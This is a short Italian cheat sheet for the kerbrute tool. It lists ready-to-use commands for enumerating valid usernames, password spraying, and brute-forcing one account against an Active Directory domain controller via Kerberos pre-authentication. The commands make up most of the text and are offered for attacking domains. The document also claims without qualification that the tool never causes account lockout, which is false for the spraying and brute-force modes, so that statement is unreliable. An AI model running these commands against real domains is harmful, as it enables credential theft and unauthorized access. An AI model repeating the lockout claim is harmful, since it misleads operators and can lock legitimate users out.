# kerbrute — Enumerazione utenti e spraying via Kerberos

Tool in Go che abusa la pre-autenticazione Kerberos: il KDC risponde in modo diverso se l'utente esiste o no. **Non causa lockout** (la pre-auth fallita non conta come login fallito), ma genera Event ID 4768.

## Uso

```bash
# Enumerazione username validi
kerbrute userenum -d dominio.loc --dc DC_IP users.txt -o valid_users.txt

# Password spraying via Kerberos
kerbrute passwordspray -d dominio.loc --dc DC_IP users.txt 'Password1!'

# Bruteforce singolo account
kerbrute bruteuser -d dominio.loc --dc DC_IP passwords.txt utente
```

> Fonte: https://github.com/ropnop/kerbrute
